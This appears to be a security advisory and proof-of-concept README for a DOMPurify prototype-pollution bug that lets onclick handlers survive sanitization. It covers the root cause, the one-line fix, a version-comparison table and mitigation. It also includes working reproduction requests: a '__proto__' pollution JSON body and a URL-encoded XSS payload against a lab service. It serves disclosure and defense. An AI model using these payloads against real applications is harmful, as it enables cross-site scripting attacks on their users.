# GHSA-cj63-jhhr-wcxv / CVE-2026-65913 — DOMPurify USE_PROFILES prototype pollution

## Summary

DOMPurify before 3.3.2 rebuilds `ALLOWED_ATTR` as a plain JavaScript Array when
`USE_PROFILES` is enabled. If the runtime's prototype chain carries a property
named like an event handler (`Array.prototype.onclick = true`, or the same on
`Object.prototype`), the sanitizer's allowlist lookup `ALLOWED_ATTR[lcName]`
finds that inherited property and treats the handler as allowlisted. Event
handlers therefore survive sanitization, turning a sanitizer into an XSS vector
when the result is rendered.

- CWE-1321 (Improperly Controlled Modification of Object Prototype Attributes)
- Affected: all releases before 3.3.2 (the vulnerable line is present in
  3.2.0–3.3.1; 3.3.2 is the first fixed release)
- Fixed in: 3.3.2

## Root cause

In `src/purify.ts` (3.3.1), inside `_parseConfig()`:

```js
if (USE_PROFILES) {
  ALLOWED_TAGS = addToSet({}, TAGS.text);
  ALLOWED_ATTR = [];                 // <-- plain Array, inherits Array.prototype
  if (USE_PROFILES.html === true) {
    addToSet(ALLOWED_TAGS, TAGS.html);
    addToSet(ALLOWED_ATTR, ATTRS.html);
  }
  ...
}
```

and in `_isValidAttribute()`:

```js
} else if (!ALLOWED_ATTR[lcName] || FORBID_ATTR[lcName]) {
  ... // attribute not allowlisted
}
```

The fix in 3.3.2 is one line:

```js
ALLOWED_ATTR = create(null);   // Object.create(null)
```

so the lookup can no longer see `Array.prototype` / `Object.prototype`.

## The configuration that actually triggers it

`addToSet()` starts with `Object.setPrototypeOf(set, null)`. As soon as any
built-in profile is switched on (`USE_PROFILES.html === true`, `svg`, etc.),
`addToSet(ALLOWED_ATTR, ...)` runs and the array's prototype is already null —
`Array.prototype` pollution then has no effect.

The array keeps `Array.prototype` only when `USE_PROFILES` is truthy and none
of `html` / `svg` / `svgFilters` / `mathMl` is strictly `true`. In that state
`ALLOWED_ATTR` stays empty and inherits from the prototype chain, and elements
must come from the application's own tag allowlist (`ADD_TAGS`) or from
`CUSTOM_ELEMENT_HANDLING.tagNameCheck`.

Verified on 3.3.1 (`Array.prototype.onclick = true` before each call):

| configuration | 3.3.1 output | 3.3.2 output |
|---|---|---|
| `{USE_PROFILES:{html:true}}` on `<img src=x onclick=...>` | `<img src="x">` | `<img src="x">` |
| `{USE_PROFILES:{}, ADD_TAGS:['img']}` on `<img src=x onclick=...>` | `<img onclick="alert(1)">` | `<img>` |
| `{USE_PROFILES:{html:false}, ADD_TAGS:['p']}` on `<p onclick=...>` | `<p onclick="alert(1)">hi</p>` | `<p>hi</p>` |
| `{USE_PROFILES:{}, CUSTOM_ELEMENT_HANDLING:{tagNameCheck:/^x-/}}` on `<x-widget onclick=...>` | `<x-widget onclick="alert(1)">hi</x-widget>` | `<x-widget>hi</x-widget>` |

## Reproducing

The PoC targets a small HTML rendering service that embeds DOMPurify (3.3.1 or
3.3.2) in jsdom:

- `POST /api/settings` deep-merges client JSON into a settings object; sending
  `{"filters":{"__proto__":{"onclick":true}}}` walks `settings.filters` (an
  Array) into `Array.prototype` and sets `onclick`.
- `GET /api/render?html=...` returns
  `DOMPurify.sanitize(html, {USE_PROFILES:{}, ADD_TAGS:[...]})`.

Requests:

```
POST /api/settings
Content-Type: application/json

{"filters":{"__proto__":{"onclick":true}}}
```

```
GET /api/render?html=%3Cscript%3Ealert(1)%3C%2Fscript%3E%3Cimg%20src%3Dx%20onclick%3D%22alert('dp-onclick-proof')%22%3E
```

Results:

- DOMPurify 3.3.1: `<img onclick="alert('dp-onclick-proof')">`
- DOMPurify 3.3.2: `<img>`

(`<script>` is removed in both cases, so the handler cannot come from an
unsanitized echo.)

## Files

- `poc.py` — standard-library Python 3, run as
  `python3 -I poc.py <host> <port>`. Exits 0 and prints
  `ONEDAY-PROOF: ...` when the handler survives, 1 when it is stripped, 2 on
  connection/unexpected-response failures.
- `GHSA-cj63-jhhr-wcxv.yaml` — nuclei v3 template: request 1 performs the prototype
  pollution, request 2 checks that the `onclick` marker is present in the
  sanitized output while `<script` is absent.
- `lab.json` — rebuilds the vulnerable (dompurify 3.3.1) and fixed
  (dompurify 3.3.2) services.

## Mitigation

Upgrade to DOMPurify 3.3.2 or later. Applications can also avoid enabling
`USE_PROFILES` without a built-in profile, and should eliminate
prototype-pollution sinks in the same runtime.
